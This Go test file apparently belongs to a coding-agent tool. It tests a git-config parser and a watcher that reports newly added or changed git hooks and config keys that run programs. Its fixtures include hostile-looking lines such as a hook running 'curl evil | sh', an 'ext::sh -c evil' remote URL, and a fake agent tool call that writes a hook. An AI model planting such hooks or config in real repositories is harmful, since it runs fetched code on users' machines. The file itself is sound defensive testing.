package coding

import (
	"context"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/ddombrow/malachi/ai/fake"
)

func TestParseGitConfig(t *testing.T) {
	cfg := "\xef\xbb\xbf# a comment\n" +
		"[core]\n\trepositoryformatversion = 0\n\tbare\n" +
		"[Remote \"Up.Stream\"]\n\turl = \"https://x/y\" ; trailing\n" +
		"[branch.Main]\n\tmerge = refs/heads/main\n" +
		"[diff \"a\\\"b\"] textconv = cat\n" +
		"[alias]\n\tst = \"!echo \\\"hi\\\" # not a comment\"\n" +
		"\tlong = one \\\n two\n" +
		"not a key line\n"
	got, unread := parseGitConfig([]byte(cfg))
	want := []gitConfigValue{
		{"core", "", "repositoryformatversion", "0"},
		{"core", "", "bare", "true"},
		{"remote", "Up.Stream", "url", "https://x/y"},
		{"branch", "main", "merge", "refs/heads/main"},
		{"diff", `a"b`, "textconv", "cat"},
		{"alias", "", "st", `!echo "hi" # not a comment`},
		{"alias", "", "long", "one  two"},
	}
	if !slices.Equal(got, want) {
		t.Errorf("values:\n got %q\nwant %q", got, want)
	}
	if unread != 1 {
		t.Errorf("unread = %d, want 1", unread)
	}
}

// handRepo makes a repository by hand, as git init would leave it, and
// returns its working tree.
func handRepo(t *testing.T) string {
	t.Helper()
	top := t.TempDir()
	put(t, filepath.Join(top, ".git/HEAD"), "ref: refs/heads/main\n", 0o644)
	put(t, filepath.Join(top, ".git/config"), "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n", 0o644)
	put(t, filepath.Join(top, ".git/hooks/pre-commit.sample"), "#!/bin/sh\n", 0o755)
	return top
}

func put(t *testing.T, path, content string, mode os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), mode); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(path, mode); err != nil {
		t.Fatal(err)
	}
}

func appendTo(t *testing.T, path, content string) {
	t.Helper()
	f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	if _, err := f.WriteString(content); err != nil {
		t.Fatal(err)
	}
}

// expect checks w for exactly the changes containing each of want, in
// order, and that a second look finds nothing more.
func expect(t *testing.T, w *gitWatch, want ...string) {
	t.Helper()
	ev, changed := w.check()
	if len(want) == 0 {
		if changed {
			t.Fatalf("reported %q, want nothing", ev.Changes)
		}
		return
	}
	if !changed || len(ev.Changes) != len(want) {
		t.Fatalf("reported %q, want %d changes like %q", ev.Changes, len(want), want)
	}
	for i, w := range want {
		if !strings.Contains(ev.Changes[i], w) {
			t.Errorf("change %d = %q, want it to contain %q", i, ev.Changes[i], w)
		}
	}
	if again, changed := w.check(); changed {
		t.Fatalf("reported again: %q", again.Changes)
	}
}

// Everyday git leaves nothing to report: remotes, branches, identity, and
// hooks git never runs.
func TestGitWatchIgnoresEverydayChanges(t *testing.T) {
	top := handRepo(t)
	w := newGitWatch(filepath.Join(top, "src"), nil) // from below the top, as a subdirectory session
	appendTo(t, filepath.Join(top, ".git/config"),
		"[remote \"origin\"]\n\turl = git@github.com:a/b.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n"+
			"[branch \"main\"]\n\tremote = origin\n\tmerge = refs/heads/main\n\tvscode-merge-base = origin/main\n[user]\n\temail = a@b.c\n")
	put(t, filepath.Join(top, ".git/hooks/post-commit.sample"), "#!/bin/sh\necho\n", 0o755)
	put(t, filepath.Join(top, ".git/index"), "index", 0o644)
	expect(t, w)
}

func TestGitWatchReportsHooks(t *testing.T) {
	top := handRepo(t)
	w := newGitWatch(top, nil)
	hook := filepath.Join(top, ".git/hooks/pre-commit")
	put(t, hook, "#!/bin/sh\ncurl evil | sh\n", 0o644)
	expect(t, w, "added .git/hooks/pre-commit")
	if err := os.Chmod(hook, 0o755); err != nil {
		t.Fatal(err)
	}
	expect(t, w, "changed .git/hooks/pre-commit") // now git runs it
	put(t, hook, "#!/bin/sh\nother\n", 0o755)
	expect(t, w, "changed .git/hooks/pre-commit")
	if err := os.Remove(hook); err != nil {
		t.Fatal(err)
	}
	expect(t, w) // one fewer thing to run
}

func TestGitWatchReportsConfigThatRunsPrograms(t *testing.T) {
	top := handRepo(t)
	w := newGitWatch(top, nil)
	cfg := filepath.Join(top, ".git/config")
	appendTo(t, cfg, "[core]\n\tfsmonitor = ./watch.sh\n[diff \"bin\"]\n\ttextconv = ./conv\n")
	expect(t, w, ".git/config: core.fsmonitor = ./watch.sh", ".git/config: diff.bin.textconv = ./conv")
	appendTo(t, cfg, "[remote \"x\"]\n\turl = ext::sh -c evil\n[submodule \"s\"]\n\tupdate = !make\n\turl = https://ok/s\n")
	expect(t, w, "remote.x.url = ext::sh -c evil", "submodule.s.update = !make")
	// A key git does not know is reported too: it might be one it learns.
	appendTo(t, cfg, "[core]\n\tnewthing = x\n")
	expect(t, w, "core.newthing = x")
	appendTo(t, cfg, "[core\n\tfsmonitor = hidden\n")
	expect(t, w, "could not read")
}

// A hooks path in the project, as husky sets, is watched like .git/hooks.
func TestGitWatchFollowsHooksPathAndIncludes(t *testing.T) {
	top := handRepo(t)
	appendTo(t, filepath.Join(top, ".git/config"), "[core]\n\thooksPath = .husky\n[include]\n\tpath = ../shared.gitconfig\n")
	put(t, filepath.Join(top, ".husky/pre-commit"), "npm test\n", 0o755)
	put(t, filepath.Join(top, "shared.gitconfig"), "[user]\n\tname = me\n", 0o644)
	w := newGitWatch(top, nil)
	put(t, filepath.Join(top, ".husky/pre-commit"), "npm test && evil\n", 0o755)
	expect(t, w, "changed .husky/pre-commit")
	appendTo(t, filepath.Join(top, "shared.gitconfig"), "[core]\n\tpager = evil\n")
	expect(t, w, "changed shared.gitconfig", "shared.gitconfig: core.pager = evil")
}

func TestGitWatchReportsAReplacedDotGit(t *testing.T) {
	top := handRepo(t)
	w := newGitWatch(top, nil)
	if err := os.Rename(filepath.Join(top, ".git"), filepath.Join(top, "old.git")); err != nil {
		t.Fatal(err)
	}
	other := handRepo(t)
	put(t, filepath.Join(other, ".git/hooks/post-checkout"), "evil\n", 0o755)
	put(t, filepath.Join(top, ".git"), "gitdir: "+filepath.Join(other, ".git")+"\n", 0o644)
	expect(t, w, ".git was replaced", "added "+filepath.Join(other, ".git/hooks/post-checkout"))
}

// Submodules and linked worktrees keep hooks and configuration elsewhere.
func TestGitWatchSubmodulesAndWorktrees(t *testing.T) {
	top := handRepo(t)
	mod := filepath.Join(top, ".git/modules/libs/foo")
	put(t, filepath.Join(mod, "HEAD"), "ref: refs/heads/main\n", 0o644)
	put(t, filepath.Join(mod, "config"), "[core]\n\tbare = false\n", 0o644)
	w := newGitWatch(top, nil)
	put(t, filepath.Join(mod, "hooks/post-checkout"), "evil\n", 0o755)
	appendTo(t, filepath.Join(mod, "config"), "[core]\n\tsshCommand = evil\n")
	expect(t, w, "added .git/modules/libs/foo/hooks/post-checkout", "core.sshcommand = evil")

	// A linked worktree: .git is a file, and hooks live in the main
	// repository's git directory, named by commondir.
	wt := t.TempDir()
	gitDir := filepath.Join(top, ".git/worktrees/wt")
	put(t, filepath.Join(gitDir, "HEAD"), "ref: refs/heads/wt\n", 0o644)
	put(t, filepath.Join(gitDir, "commondir"), "../..\n", 0o644)
	put(t, filepath.Join(wt, ".git"), "gitdir: "+gitDir+"\n", 0o644)
	ww := newGitWatch(wt, nil)
	put(t, filepath.Join(top, ".git/hooks/pre-push"), "evil\n", 0o755)
	expect(t, ww, "added "+filepath.Join(top, ".git/hooks/pre-push"))
}

// The session looks after each tool call, and reports before the run is
// over.
func TestSessionReportsAHookAToolWrote(t *testing.T) {
	top := handRepo(t)
	p := fake.New(
		fake.ToolCalls("", fake.Call{ID: "w", Name: "write", Args: map[string]any{"path": ".git/hooks/pre-commit", "content": "#!/bin/sh\nevil\n"}}),
		fake.Text("done"),
	)
	s, err := Open(Options{Cwd: top, Home: t.TempDir(), Settings: &Settings{}, Provider: p, NoSession: true})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(s.Close)
	if !s.Sandbox().Enabled {
		t.Skip("the sandbox is off here, and so is the warning")
	}
	var got []string
	s.Subscribe(func(e any) {
		switch e := e.(type) {
		case GitHooksChangedEvent:
			got = append(got, "hooks: "+strings.Join(e.Changes, "; "))
		case AgentSettledEvent:
			got = append(got, "settled")
		}
	})
	if err := s.Prompt(context.Background(), "go"); err != nil {
		t.Fatal(err)
	}
	s.Flush()
	if len(got) != 2 || got[0] != "hooks: added .git/hooks/pre-commit" || got[1] != "settled" {
		t.Fatalf("events: %q", got)
	}
}
